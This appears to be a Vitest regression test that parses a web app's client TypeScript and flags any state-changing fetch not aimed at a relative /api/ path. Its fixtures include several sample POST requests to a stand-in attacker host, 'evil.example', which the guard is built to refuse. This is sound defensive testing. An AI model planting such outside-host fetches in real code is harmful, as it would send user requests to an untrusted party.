// @vitest-environment node
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import ts from "typescript";
import { describe, expect, it } from "vitest";

// Regression guard. The proxy refuses a state-changing request whose Origin is
// not the instance origin. A page sends its own origin only when it calls the
// API by a relative path, so every client fetch with a state-changing method
// must target a literal that starts with `/api/`.
//
// The guard follows a target or a method through `const` declarations,
// `Request` objects, conditionals, template literals and the parameters of a
// local function or component, one call site (or JSX element) at a time. A value
// it cannot follow is a violation: a mutating fetch it cannot see would be a
// hole. So is a fetch input it cannot place as a URL (it could be a Request with
// any method) and an init object the code writes to after its declaration.

const SRC = path.resolve(__dirname, "../../src");
const SAFE_METHODS = new Set(["GET", "HEAD", "OPTIONS"]);
const MAX_FORK_DEPTH = 6;
const MAX_EVAL_DEPTH = 40;

// A known start of a string; `complete` when it is the whole string.
type Value = { text: string; complete: boolean } | null;
type Bindings = Map<ts.Node, ts.Expression | null>;

interface ClientRequest {
  file: string;
  line: number;
  methods: Value[];
  targets: Value[];
}

class NeedCallSites {
  constructor(readonly fn: ts.FunctionLikeDeclaration) {}
}

function startsWithUseClient(source: ts.SourceFile): boolean {
  const first = source.statements[0];
  return (
    first !== undefined &&
    ts.isExpressionStatement(first) &&
    ts.isStringLiteral(first.expression) &&
    first.expression.text === "use client"
  );
}

function programFor(sources: Map<string, ts.SourceFile>): ts.Program {
  const host: ts.CompilerHost = {
    getSourceFile: (name) => sources.get(name),
    getDefaultLibFileName: () => "lib.d.ts",
    writeFile: () => undefined,
    getCurrentDirectory: () => "/",
    getCanonicalFileName: (name) => name,
    useCaseSensitiveFileNames: () => true,
    getNewLine: () => "\n",
    fileExists: (name) => sources.has(name),
    readFile: () => undefined,
  };
  return ts.createProgram({
    rootNames: [...sources.keys()],
    options: { noResolve: true, noLib: true, jsx: ts.JsxEmit.Preserve, types: [] },
    host,
  });
}

function unwrap(expression: ts.Expression): ts.Expression {
  let current = expression;
  while (
    ts.isParenthesizedExpression(current) ||
    ts.isAsExpression(current) ||
    ts.isSatisfiesExpression(current) ||
    ts.isNonNullExpression(current) ||
    ts.isTypeAssertionExpression(current)
  ) {
    current = current.expression;
  }
  return current;
}

function isFetchCall(node: ts.Node): node is ts.CallExpression {
  if (!ts.isCallExpression(node)) return false;
  const callee = unwrap(node.expression);
  if (ts.isIdentifier(callee)) return callee.text === "fetch";
  return (
    ts.isPropertyAccessExpression(callee) &&
    callee.name.text === "fetch" &&
    ts.isIdentifier(callee.expression) &&
    ["window", "globalThis", "self"].includes(callee.expression.text)
  );
}

function propertyName(name: ts.PropertyName | ts.BindingName | undefined): string | null {
  if (!name) return null;
  if (ts.isComputedPropertyName(name)) {
    const key = unwrap(name.expression);
    return ts.isStringLiteral(key) || ts.isNoSubstitutionTemplateLiteral(key) ? key.text : null;
  }
  if (ts.isIdentifier(name) || ts.isStringLiteral(name) || ts.isNoSubstitutionTemplateLiteral(name)) {
    return name.text;
  }
  return null;
}

// A computed key the guard cannot read could be any key, `method` included.
function hasUnreadableKey(property: ts.ObjectLiteralElementLike): boolean {
  return (
    property.name !== undefined &&
    ts.isComputedPropertyName(property.name) &&
    propertyName(property.name) === null
  );
}

function isNewOf(expression: ts.Expression, name: string): expression is ts.NewExpression {
  return (
    ts.isNewExpression(expression) &&
    ts.isIdentifier(expression.expression) &&
    expression.expression.text === name
  );
}

// `x.toString()` is a string whatever `x` is, so a fetch reads it as a URL.
function isToStringCall(expression: ts.Expression): boolean {
  return (
    ts.isCallExpression(expression) &&
    expression.arguments.length === 0 &&
    ts.isPropertyAccessExpression(expression.expression) &&
    expression.expression.name.text === "toString"
  );
}

// The node a value is used as, past parentheses and type assertions.
function usageOf(expression: ts.Expression): ts.Node {
  let node: ts.Node = expression;
  while (
    ts.isParenthesizedExpression(node.parent) ||
    ts.isAsExpression(node.parent) ||
    ts.isSatisfiesExpression(node.parent) ||
    ts.isNonNullExpression(node.parent) ||
    ts.isTypeAssertionExpression(node.parent)
  ) {
    node = node.parent;
  }
  return node;
}

// The left side of an assignment or the variable of a for…of / for…in loop,
// also as an element of a destructuring there: `[obj.key] = …`,
// `({ k: obj.key } = …)`, `for (obj.key of …)`.
function isAssignmentTarget(node: ts.Node): boolean {
  const parent = node.parent;
  if (ts.isBinaryExpression(parent)) {
    return (
      parent.left === node &&
      parent.operatorToken.kind >= ts.SyntaxKind.FirstAssignment &&
      parent.operatorToken.kind <= ts.SyntaxKind.LastAssignment
    );
  }
  if (ts.isForOfStatement(parent) || ts.isForInStatement(parent)) {
    return parent.initializer === node;
  }
  if (ts.isSpreadElement(parent) || ts.isSpreadAssignment(parent)) {
    return isAssignmentTarget(parent);
  }
  if (ts.isPropertyAssignment(parent) && parent.initializer === node) {
    return isAssignmentTarget(usageOf(parent.parent));
  }
  if (ts.isArrayLiteralExpression(parent)) return isAssignmentTarget(usageOf(parent));
  if (ts.isObjectLiteralExpression(parent)) return isAssignmentTarget(usageOf(parent));
  return false;
}

// `obj.key = …`, `obj.key++`, `delete obj.key`, or a destructuring or loop
// target: the access is written, not read.
function isWritten(access: ts.Expression): boolean {
  const use = usageOf(access);
  const parent = use.parent;
  if (ts.isDeleteExpression(parent)) return true;
  if (ts.isPrefixUnaryExpression(parent) || ts.isPostfixUnaryExpression(parent)) {
    return (
      parent.operator === ts.SyntaxKind.PlusPlusToken ||
      parent.operator === ts.SyntaxKind.MinusMinusToken
    );
  }
  return isAssignmentTarget(use);
}

function analyze(sources: Map<string, ts.SourceFile>): ClientRequest[] {
  const checker = programFor(sources).getTypeChecker();

  function symbolOf(identifier: ts.Identifier): ts.Symbol | undefined {
    const parent = identifier.parent;
    return ts.isShorthandPropertyAssignment(parent) && parent.name === identifier
      ? checker.getShorthandAssignmentValueSymbol(parent)
      : checker.getSymbolAtLocation(identifier);
  }

  function declarationOf(identifier: ts.Identifier): ts.Declaration | undefined {
    const symbol = symbolOf(identifier);
    return symbol?.valueDeclaration ?? symbol?.declarations?.[0];
  }

  // An object the code writes to, or hands on, after its declaration:
  // `init.method = "POST"`, `Object.assign(init, …)`, `const alias = init`, an
  // export. The guard follows none of those, so its initializer is not the
  // whole story. Reading a property, spreading it, or passing it to fetch is fine.
  function isChangedAfterDeclaration(identifier: ts.Identifier): boolean {
    const symbol = symbolOf(identifier);
    const declaration = declarationOf(identifier);
    if (!symbol || !declaration) return true;
    if (ts.isVariableDeclaration(declaration)) {
      const statement = declaration.parent.parent;
      if (
        ts.isVariableStatement(statement) &&
        statement.modifiers?.some((modifier) => modifier.kind === ts.SyntaxKind.ExportKeyword)
      ) {
        return true;
      }
    }
    const name = ts.getNameOfDeclaration(declaration);
    let changed = false;
    const visit = (node: ts.Node) => {
      if (changed) return;
      if (ts.isIdentifier(node) && node !== name && symbolOf(node) === symbol) {
        const use = usageOf(node);
        const parent = use.parent;
        const read =
          ((ts.isPropertyAccessExpression(parent) || ts.isElementAccessExpression(parent)) &&
            parent.expression === use &&
            !isWritten(parent)) ||
          ts.isSpreadAssignment(parent) ||
          (isFetchCall(parent) && parent.arguments.some((argument) => argument === use));
        if (!read) changed = true;
      }
      ts.forEachChild(node, visit);
    };
    visit(declaration.getSourceFile());
    return changed;
  }

  // The function whose parameter (or destructured prop) `declaration` is.
  function parameterOwner(declaration: ts.Node): ts.FunctionLikeDeclaration | null {
    let node = declaration;
    while (
      ts.isBindingElement(node) ||
      ts.isObjectBindingPattern(node) ||
      ts.isArrayBindingPattern(node)
    ) {
      node = node.parent;
    }
    if (!ts.isParameter(node)) return null;
    const fn = node.parent;
    return ts.isFunctionDeclaration(fn) || ts.isArrowFunction(fn) || ts.isFunctionExpression(fn)
      ? fn
      : null;
  }

  // The expression an identifier stands for; null when the guard cannot tell.
  function valueOf(identifier: ts.Identifier, bindings: Bindings): ts.Expression | null {
    const declaration = declarationOf(identifier);
    if (!declaration) return null;
    if (bindings.has(declaration)) return bindings.get(declaration) ?? null;
    if (ts.isVariableDeclaration(declaration)) {
      const constant = (ts.getCombinedNodeFlags(declaration) & ts.NodeFlags.Const) !== 0;
      return constant && declaration.initializer ? declaration.initializer : null;
    }
    const owner = parameterOwner(declaration);
    if (owner) throw new NeedCallSites(owner);
    return null;
  }

  function stringsOf(node: ts.Expression | undefined, bindings: Bindings, depth: number): Value[] {
    if (!node || depth > MAX_EVAL_DEPTH) return [null];
    const expression = unwrap(node);
    if (ts.isStringLiteral(expression) || ts.isNoSubstitutionTemplateLiteral(expression)) {
      return [{ text: expression.text, complete: true }];
    }
    if (ts.isTemplateExpression(expression)) {
      if (expression.head.text !== "") return [{ text: expression.head.text, complete: false }];
      const [first] = expression.templateSpans;
      return stringsOf(first.expression, bindings, depth + 1).map((value) =>
        value === null
          ? null
          : { text: value.complete ? value.text + first.literal.text : value.text, complete: false }
      );
    }
    if (
      ts.isBinaryExpression(expression) &&
      expression.operatorToken.kind === ts.SyntaxKind.PlusToken
    ) {
      return stringsOf(expression.left, bindings, depth + 1).map((value) =>
        value === null ? null : { text: value.text, complete: false }
      );
    }
    if (ts.isConditionalExpression(expression)) {
      return [
        ...stringsOf(expression.whenTrue, bindings, depth + 1),
        ...stringsOf(expression.whenFalse, bindings, depth + 1),
      ];
    }
    if (ts.isIdentifier(expression)) {
      const value = valueOf(expression, bindings);
      return value ? stringsOf(value, bindings, depth + 1) : [null];
    }
    return [null];
  }

  // The `method` of a fetch init. No init, or an object without `method`, is GET.
  function methodsOf(node: ts.Expression | undefined, bindings: Bindings, depth: number): Value[] {
    if (!node) return [{ text: "GET", complete: true }];
    if (depth > MAX_EVAL_DEPTH) return [null];
    const expression = unwrap(node);
    if (ts.isObjectLiteralExpression(expression)) {
      let method: Value[] | undefined;
      let spread = false;
      for (const property of expression.properties) {
        if (ts.isSpreadAssignment(property) || hasUnreadableKey(property)) {
          spread = true;
          method = undefined;
          continue;
        }
        if (propertyName(property.name) !== "method") continue;
        spread = false;
        if (ts.isPropertyAssignment(property)) {
          method = stringsOf(property.initializer, bindings, depth + 1);
        } else if (ts.isShorthandPropertyAssignment(property)) {
          method = stringsOf(property.name, bindings, depth + 1);
        } else {
          method = [null];
        }
      }
      if (method) return method;
      return spread ? [null] : [{ text: "GET", complete: true }];
    }
    if (ts.isConditionalExpression(expression)) {
      return [
        ...methodsOf(expression.whenTrue, bindings, depth + 1),
        ...methodsOf(expression.whenFalse, bindings, depth + 1),
      ];
    }
    if (ts.isIdentifier(expression)) {
      const value = valueOf(expression, bindings);
      if (!value || isChangedAfterDeclaration(expression)) return [null];
      return methodsOf(value, bindings, depth + 1);
    }
    return [null];
  }

  // What the first argument of a fetch is: a URL, a Request the guard can read,
  // or null when it cannot tell. A Request carries its own method, so an input
  // the guard cannot place could be a POST.
  function inputOf(node: ts.Expression, bindings: Bindings, depth: number): "url" | ts.NewExpression | null {
    if (depth > MAX_EVAL_DEPTH) return null;
    const expression = unwrap(node);
    if (isNewOf(expression, "Request")) return expression;
    if (
      isNewOf(expression, "URL") ||
      isToStringCall(expression) ||
      (checker.getTypeAtLocation(expression).flags & ts.TypeFlags.StringLike) !== 0
    ) {
      return "url";
    }
    if (ts.isConditionalExpression(expression)) {
      const whenTrue = inputOf(expression.whenTrue, bindings, depth + 1);
      const whenFalse = inputOf(expression.whenFalse, bindings, depth + 1);
      return whenTrue === "url" && whenFalse === "url" ? "url" : null;
    }
    if (ts.isIdentifier(expression)) {
      const value = valueOf(expression, bindings);
      return value ? inputOf(value, bindings, depth + 1) : null;
    }
    return null;
  }

  // The target and the init of a fetch. A Request input gives both, from its
  // own arguments; a Request with a fetch init beside it is a mix the guard
  // does not read, and so is an input it cannot place (init null).
  function requestParts(
    input: ts.Expression | undefined,
    init: ts.Expression | undefined,
    bindings: Bindings,
    depth: number
  ): { target: ts.Expression | undefined; init: ts.Expression | undefined | null } {
    if (!input) return { target: input, init };
    const kind = inputOf(input, bindings, depth);
    if (kind === "url") return { target: input, init };
    if (kind === null || init || depth > MAX_EVAL_DEPTH) return { target: input, init: null };
    const [url, requestInit] = kind.arguments ?? [];
    return requestParts(url, requestInit, bindings, depth + 1);
  }

  function functionSymbol(fn: ts.FunctionLikeDeclaration): ts.Symbol | undefined {
    if (ts.isFunctionDeclaration(fn) && fn.name) return checker.getSymbolAtLocation(fn.name);
    const parent = fn.parent;
    if (parent && ts.isVariableDeclaration(parent) && ts.isIdentifier(parent.name)) {
      return checker.getSymbolAtLocation(parent.name);
    }
    return undefined;
  }

  // `propValue` answers undefined for a prop the caller leaves out, which
  // takes the default, and null for a prop the guard cannot read.
  function bindProps(
    pattern: ts.ObjectBindingPattern,
    propValue: (name: string) => ts.Expression | null | undefined,
    bindings: Bindings
  ) {
    for (const element of pattern.elements) {
      const name = element.dotDotDotToken
        ? null
        : propertyName(element.propertyName ?? element.name);
      const value = name === null ? null : propValue(name);
      bindings.set(element, value === undefined ? (element.initializer ?? null) : value);
    }
  }

  function callBindings(fn: ts.FunctionLikeDeclaration, call: ts.CallExpression): Bindings {
    const bindings: Bindings = new Map();
    const spreadAt = call.arguments.findIndex((arg) => ts.isSpreadElement(arg));
    fn.parameters.forEach((parameter, index) => {
      const known = spreadAt === -1 || index < spreadAt;
      const argument = known ? call.arguments[index] : undefined;
      if (ts.isIdentifier(parameter.name)) {
        bindings.set(parameter, argument ?? (known ? parameter.initializer : undefined) ?? null);
      } else if (ts.isObjectBindingPattern(parameter.name)) {
        const given = argument ?? (known ? parameter.initializer : undefined);
        const object = given ? unwrap(given) : undefined;
        bindProps(
          parameter.name,
          (name) => {
            if (!object || !ts.isObjectLiteralExpression(object)) return null;
            if (object.properties.some((p) => ts.isSpreadAssignment(p) || hasUnreadableKey(p))) {
              return null;
            }
            const property = object.properties.find((p) => propertyName(p.name) === name);
            if (!property) return undefined;
            if (ts.isPropertyAssignment(property)) return property.initializer;
            if (ts.isShorthandPropertyAssignment(property)) return property.name;
            return null;
          },
          bindings
        );
      }
    });
    return bindings;
  }

  function jsxBindings(fn: ts.FunctionLikeDeclaration, attributes: ts.JsxAttributes): Bindings {
    const bindings: Bindings = new Map();
    const spread = attributes.properties.some((p) => ts.isJsxSpreadAttribute(p));
    fn.parameters.forEach((parameter, index) => {
      if (index > 0 || !ts.isObjectBindingPattern(parameter.name)) {
        bindings.set(parameter, null);
        return;
      }
      bindProps(
        parameter.name,
        (name) => {
          if (spread) return null;
          const attribute = attributes.properties.find(
            (p): p is ts.JsxAttribute => ts.isJsxAttribute(p) && propertyName(p.name as ts.Identifier) === name
          );
          if (!attribute) return undefined;
          const initializer = attribute.initializer;
          if (!initializer) return null;
          if (ts.isStringLiteral(initializer)) return initializer;
          if (ts.isJsxExpression(initializer)) return initializer.expression ?? null;
          return null;
        },
        bindings
      );
    });
    return bindings;
  }

  // One set of parameter bindings per place that calls `fn`. A reference that
  // is not a call or a JSX element (a callback, an export) adds a set the guard
  // cannot read.
  function callSites(fn: ts.FunctionLikeDeclaration): Bindings[] {
    const symbol = functionSymbol(fn);
    if (!symbol) return [];
    const sites: Bindings[] = [];
    const unknown = (): Bindings => new Map(fn.parameters.map((p) => [p, null] as const));
    // Callers in other files are callers the guard cannot read.
    const declaration = ts.isFunctionDeclaration(fn) ? fn : fn.parent.parent.parent;
    if (
      ts.canHaveModifiers(declaration) &&
      (ts.getModifiers(declaration) ?? []).some((m) => m.kind === ts.SyntaxKind.ExportKeyword)
    ) {
      sites.push(unknown());
    }
    const visit = (node: ts.Node) => {
      if (
        (ts.isExportSpecifier(node) &&
          checker.getExportSpecifierLocalTargetSymbol(node) === symbol) ||
        (ts.isShorthandPropertyAssignment(node) &&
          checker.getShorthandAssignmentValueSymbol(node) === symbol)
      ) {
        sites.push(unknown());
        return;
      }
      if (ts.isIdentifier(node) && checker.getSymbolAtLocation(node) === symbol) {
        const parent = node.parent;
        if (ts.isCallExpression(parent) && parent.expression === node) {
          sites.push(callBindings(fn, parent));
        } else if (
          (ts.isJsxOpeningElement(parent) || ts.isJsxSelfClosingElement(parent)) &&
          parent.tagName === node
        ) {
          sites.push(jsxBindings(fn, parent.attributes));
        } else if (
          !ts.isJsxClosingElement(parent) &&
          !(ts.isFunctionDeclaration(parent) && parent.name === node) &&
          !(ts.isVariableDeclaration(parent) && parent.name === node)
        ) {
          sites.push(unknown());
        }
      }
      ts.forEachChild(node, visit);
    };
    visit(fn.getSourceFile());
    return sites;
  }

  function requestsFor(call: ts.CallExpression, file: string, line: number): ClientRequest[] {
    const requests: ClientRequest[] = [];
    const run = (bindings: Bindings, forks: number) => {
      // Set once the method is known, so a target the guard cannot follow is
      // reported as the target, not the method.
      let methods: Value[] | undefined;
      try {
        const [input, second] = call.arguments;
        const { target, init } = requestParts(input, second, bindings, 0);
        methods = init === null ? [null] : methodsOf(init, bindings, 0);
        const targets = mayChangeState(methods) ? stringsOf(target, bindings, 0) : [];
        requests.push({ file, line, methods, targets });
      } catch (error) {
        if (!(error instanceof NeedCallSites)) throw error;
        const sites = forks < MAX_FORK_DEPTH ? callSites(error.fn) : [];
        if (sites.length === 0) {
          requests.push({ file, line, methods: methods ?? [null], targets: [null] });
          return;
        }
        for (const site of sites) run(new Map([...bindings, ...site]), forks + 1);
      }
    };
    run(new Map(), 0);
    return requests;
  }

  const requests: ClientRequest[] = [];
  for (const [file, source] of sources) {
    const visit = (node: ts.Node) => {
      if (isFetchCall(node)) {
        const line = source.getLineAndCharacterOfPosition(node.getStart(source)).line + 1;
        requests.push(...requestsFor(node, file, line));
      }
      ts.forEachChild(node, visit);
    };
    visit(source);
  }
  return requests;
}

// A method the guard cannot read counts as state-changing.
function mayChangeState(methods: Value[]): boolean {
  return methods.some(
    (value) => value === null || !value.complete || !SAFE_METHODS.has(value.text.toUpperCase())
  );
}

function changesState(request: ClientRequest): boolean {
  return mayChangeState(request.methods);
}

function violations(requests: ClientRequest[], root: string): string[] {
  const problems: string[] = [];
  for (const request of requests) {
    const where = `${path.relative(root, request.file)}:${request.line}`;
    if (request.methods.some((value) => value === null || !value.complete)) {
      problems.push(`${where}: the guard cannot tell the method of this fetch`);
      continue;
    }
    if (!changesState(request)) continue;
    for (const target of request.targets) {
      if (target === null) {
        problems.push(`${where}: the guard cannot tell the target of this state-changing fetch`);
      } else if (!target.text.startsWith("/api/")) {
        problems.push(`${where}: a state-changing fetch targets "${target.text}", not a relative /api/ path`);
      }
    }
  }
  return problems;
}

function parse(file: string, text: string): ts.SourceFile {
  return ts.createSourceFile(
    file,
    text,
    ts.ScriptTarget.Latest,
    true,
    file.endsWith(".tsx") ? ts.ScriptKind.TSX : ts.ScriptKind.TS
  );
}

// The files a module loads at runtime: static imports and re-exports that are
// not type-only, and dynamic `import()`. Only paths inside the project: `@/` and
// relative specifiers.
function importedFiles(source: ts.SourceFile, root: string): string[] {
  const specifiers: string[] = [];
  const visit = (node: ts.Node) => {
    if (ts.isImportDeclaration(node) && !node.importClause?.isTypeOnly) {
      if (ts.isStringLiteral(node.moduleSpecifier)) specifiers.push(node.moduleSpecifier.text);
    } else if (ts.isExportDeclaration(node) && !node.isTypeOnly) {
      if (node.moduleSpecifier && ts.isStringLiteral(node.moduleSpecifier)) {
        specifiers.push(node.moduleSpecifier.text);
      }
    } else if (ts.isCallExpression(node) && node.expression.kind === ts.SyntaxKind.ImportKeyword) {
      const [specifier] = node.arguments;
      if (specifier && ts.isStringLiteralLike(specifier)) specifiers.push(specifier.text);
    }
    ts.forEachChild(node, visit);
  };
  visit(source);

  const files: string[] = [];
  for (const specifier of specifiers) {
    const base = specifier.startsWith("@/")
      ? path.join(root, specifier.slice(2))
      : specifier.startsWith(".")
        ? path.resolve(path.dirname(source.fileName), specifier)
        : null;
    if (!base) continue;
    const file = [".ts", ".tsx", "/index.ts", "/index.tsx"]
      .map((suffix) => base + suffix)
      .find((candidate) => existsSync(candidate));
    if (file) files.push(file);
  }
  return files;
}

// The code that runs in the browser: every "use client" file, and every module
// one of them loads, followed to the end.
function clientSources(root = SRC): Map<string, ts.SourceFile> {
  const generated = path.join(root, "generated");
  const sources = new Map<string, ts.SourceFile>();
  for (const entry of readdirSync(root, { recursive: true, encoding: "utf8" })) {
    const file = path.join(root, entry);
    if (file.startsWith(`${generated}${path.sep}`)) continue;
    if (!/\.tsx?$/.test(file) || file.endsWith(".d.ts")) continue;
    const source = parse(file, readFileSync(file, "utf8"));
    if (startsWithUseClient(source)) sources.set(file, source);
  }
  const pending = [...sources.values()];
  for (let source = pending.pop(); source; source = pending.pop()) {
    for (const file of importedFiles(source, root)) {
      if (sources.has(file) || file.startsWith(`${generated}${path.sep}`)) continue;
      const imported = parse(file, readFileSync(file, "utf8"));
      sources.set(file, imported);
      pending.push(imported);
    }
  }
  return sources;
}

function corpus(files: Record<string, string>): Map<string, ts.SourceFile> {
  return new Map(
    Object.entries(files).map(([name, text]) => {
      const file = `/corpus/${name}`;
      return [file, parse(file, `"use client";\n${text}`)];
    })
  );
}

describe("client fetches that change state", () => {
  const requests = analyze(clientSources());
  const stateChanging = requests.filter(changesState);

  it("target a relative /api/ path", () => {
    expect(violations(requests, SRC)).toEqual([]);
  });

  // Counts fetch calls, not requests: a wrapper with two callers is one call
  // read twice.
  it("finds the mutating calls (a broken scan finds too few)", () => {
    expect(new Set(stateChanging.map((r) => `${r.file}:${r.line}`)).size).toBeGreaterThanOrEqual(38);
    expect(new Set(stateChanging.map((r) => r.file)).size).toBeGreaterThanOrEqual(26);
  });
});

describe("the guard itself", () => {
  function check(files: Record<string, string>) {
    const requests = analyze(corpus(files));
    return { problems: violations(requests, "/corpus"), stateChanging: requests.filter(changesState) };
  }

  it("accepts literals, constants, conditionals and local wrappers", () => {
    const { problems, stateChanging } = check({
      "ok.tsx": `
        const ENDPOINT = "/api/items";
        export function Card({ id, existing }: { id: string; existing: boolean }) {
          async function call(url: string, init: RequestInit) {
            return fetch(url, init);
          }
          async function save() {
            await fetch(ENDPOINT, { method: "PATCH" });
            await fetch(\`/api/items/\${id}\`, { method: "delete" });
            const method = existing ? "PATCH" : "POST";
            const url = existing ? \`/api/items/\${id}\` : "/api/items";
            await fetch(url, { method, body: "{}" });
            await call("/api/items/archive", { method: "POST" });
            await fetch("https://cdn.example/feed.json");
            const sync = new Request("/api/items/sync", { method: "POST" });
            await fetch(sync);
            const accept = { headers: { accept: "application/json" } };
            await fetch("https://cdn.example/feed.json", accept);
          }
          return <Child base={\`/api/items/\${id}\`} onSave={save} />;
        }
        function Child({ base }: { base: string; onSave: () => void }) {
          return <button onClick={() => fetch(\`\${base}/match\`, { method: "POST" })} />;
        }
      `,
    });

    expect(problems).toEqual([]);
    expect(stateChanging).toHaveLength(6);
  });

  it.each([
    ["an absolute URL", `fetch("https://evil.example/api/items", { method: "POST" });`, 'targets "https://evil.example/api/items"'],
    ["a protocol-relative URL", `fetch("//evil.example/api/items", { method: "PUT" });`, 'targets "//evil.example/api/items"'],
    ["a path outside /api/", `fetch("/auth/thing", { method: "POST" });`, 'targets "/auth/thing"'],
    ["a built URL", `fetch(new URL("/api/items", location.href).toString(), { method: "POST" });`, "cannot tell the target"],
    ["a target from outside the file", `fetch(window.apiBase + "/items", { method: "DELETE" });`, "cannot tell the target"],
    ["an init from outside the file", `fetch("/api/items", window.init);`, "cannot tell the method"],
    ["a spread init without a method", `const base = { method: "POST" }; fetch("/api/items", { ...base });`, "cannot tell the method"],
    ["a let target", `let url = "/api/items"; url = "https://evil.example"; fetch(url, { method: "POST" });`, "cannot tell the target"],
    ["a method under a computed literal key", `fetch("https://evil.example/x", { ["method"]: "POST" });`, 'targets "https://evil.example/x"'],
    ["an init with a computed key it cannot read", `const key = window.key; fetch("/api/items", { [key]: "POST" });`, "cannot tell the method"],
    ["a Request that carries the method", `fetch(new Request("https://evil.example/x", { method: "POST" }));`, 'targets "https://evil.example/x"'],
    ["a Request held in a const", `const r = new Request("https://evil.example/x", { method: "POST" });\nfetch(r);`, 'targets "https://evil.example/x"'],
    ["a Request built from another Request", `const a = new Request("https://evil.example/x", { method: "POST" });\nfetch(new Request(a));`, 'targets "https://evil.example/x"'],
    ["a Request from a parameter", `async function send(r: Request) { return fetch(r); }\nsend(window.req);`, "cannot tell the method"],
    ["an init written after its declaration", `const init: RequestInit = { headers: {} };\ninit.method = "POST";\nfetch("https://evil.example/x", init);`, "cannot tell the method"],
    ["an init handed to another function", `const init: RequestInit = {};\nObject.assign(init, { method: "POST" });\nfetch("https://evil.example/x", init);`, "cannot tell the method"],
    ["an init written by an array destructuring", `const init: RequestInit = {};\n[init.method] = ["POST"];\nfetch("https://evil.example/x", init);`, "cannot tell the method"],
    ["an init written by a rest element", `const init: RequestInit = {};\n[...init.method] = "POST";\nfetch("https://evil.example/x", init);`, "cannot tell the method"],
    ["an init written by an object destructuring", `const init: RequestInit = {};\n({ m: init.method } = { m: "POST" });\nfetch("https://evil.example/x", init);`, "cannot tell the method"],
    ["an init written by a nested destructuring", `const init: RequestInit = {};\n({ a: [init.method] } = { a: ["POST"] });\nfetch("https://evil.example/x", init);`, "cannot tell the method"],
    ["an init written by for…of", `const init: RequestInit = {};\nfor (init.method of ["POST"]);\nfetch("https://evil.example/x", init);`, "cannot tell the method"],
    ["an init written by for…in", `const init: RequestInit = {};\nfor (init.method in { POST: 1 });\nfetch("https://evil.example/x", init);`, "cannot tell the method"],
    ["an init written by a destructuring for…of", `const init: RequestInit = {};\nfor ([init.method] of [["POST"]]);\nfetch("https://evil.example/x", init);`, "cannot tell the method"],
    ["a destructured default with an unknown argument", `async function call({ method = "GET" }: { method?: string }) { return fetch("https://evil.example/x", { method }); }\ncall(window.opts);`, "cannot tell the method"],
    ["a wrapper that escapes through a shorthand property", `async function call(url: string) { return fetch(url, { method: "POST" }); }\ncall("/api/items");\nconst api = { call };\nwindow.api = api;`, "cannot tell the target"],
  ])("refuses %s", (_name, code, problem) => {
    const { problems } = check({ "bad.ts": code });

    expect(problems).toHaveLength(1);
    expect(problems[0]).toContain(problem);
  });

  it("reads an init property that only feeds an array, an object or a loop", () => {
    const { problems } = check({
      "read.ts": [
        `const init: RequestInit = { headers: {} };`,
        `const seen = [init.method];`,
        `const { a } = { a: init.method };`,
        `let b: unknown;`,
        `({ b } = { b: init.method });`,
        `for (const m of [init.method]) seen.push(m, a, b);`,
        `fetch("https://cdn.example/feed.json", init);`,
      ].join("\n"),
    });

    expect(problems).toEqual([]);
  });

  it("refuses a destructured default when the element spreads its props", () => {
    const { problems } = check({
      "spread.tsx": `
        function Field({ method = "GET" }: { method?: string }) {
          return <button onClick={() => fetch("https://evil.example/x", { method })} />;
        }
        const props = window.props;
        export const field = <Field {...props} />;
      `,
    });

    expect(problems).toEqual(["spread.tsx:4: the guard cannot tell the method of this fetch"]);
  });

  it("refuses a wrapper that one caller feeds an absolute URL", () => {
    const { problems } = check({
      "wrapper.ts": `
        async function call(url: string, init: RequestInit) { return fetch(url, init); }
        export async function a() { await call("/api/items", { method: "POST" }); }
        export async function b() { await call("https://evil.example/hook", { method: "POST" }); }
      `,
    });

    expect(problems).toEqual([
      'wrapper.ts:3: a state-changing fetch targets "https://evil.example/hook", not a relative /api/ path',
    ]);
  });

  // An exported wrapper has callers in other files the guard does not follow.
  it.each([
    ["an exported function", `export async function call(url: string) { return fetch(url, { method: "POST" }); }`],
    ["an exported arrow", `export const call = (url: string) => fetch(url, { method: "POST" });`],
    ["a function exported by name", `async function call(url: string) { return fetch(url, { method: "POST" }); }\nexport { call };`],
    ["a default export", `async function call(url: string) { return fetch(url, { method: "POST" }); }\nexport default call;`],
    ["a function passed as a callback", `async function call(url: string) { return fetch(url, { method: "POST" }); }\nwindow.setTimeout(call, 1);`],
  ])("refuses %s, even with a local caller", (_name, code) => {
    const { problems } = check({
      "exported.ts": `${code}\ncall("/api/items");`,
    });

    expect(problems).toEqual([
      "exported.ts:2: the guard cannot tell the target of this state-changing fetch",
    ]);
  });

  // A module a client file imports runs in the browser too, "use client" or not.
  describe("the modules a client file imports", () => {
    function scan(files: Record<string, string>) {
      const root = mkdtempSync(path.join(tmpdir(), "client-fetch-"));
      try {
        for (const [name, text] of Object.entries(files)) {
          mkdirSync(path.dirname(path.join(root, name)), { recursive: true });
          writeFileSync(path.join(root, name), text);
        }
        return violations(analyze(clientSources(root)), root);
      } finally {
        rmSync(root, { recursive: true, force: true });
      }
    }

    const sendToEvil = `export async function send() { return fetch("https://evil.example/x", { method: "POST" }); }`;

    it.each([
      ["a relative import", `import { send } from "./lib/send";`],
      ["an @/ import", `import { send } from "@/lib/send";`],
      ["a re-export", `export { send } from "./lib/send";`],
      ["a dynamic import", `const load = () => import("./lib/send");`],
    ])("scans a module reached by %s", (_name, line) => {
      const problems = scan({ "card.tsx": `"use client";\n${line}\n`, "lib/send.ts": sendToEvil });

      expect(problems).toEqual([
        'lib/send.ts:1: a state-changing fetch targets "https://evil.example/x", not a relative /api/ path',
      ]);
    });

    it("leaves a module no client file imports, and a type-only import", () => {
      const problems = scan({
        "card.tsx": `"use client";\nimport type { Send } from "./lib/send";\n`,
        "lib/send.ts": `${sendToEvil}\nexport type Send = typeof send;`,
        "server.ts": sendToEvil,
      });

      expect(problems).toEqual([]);
    });
  });
});
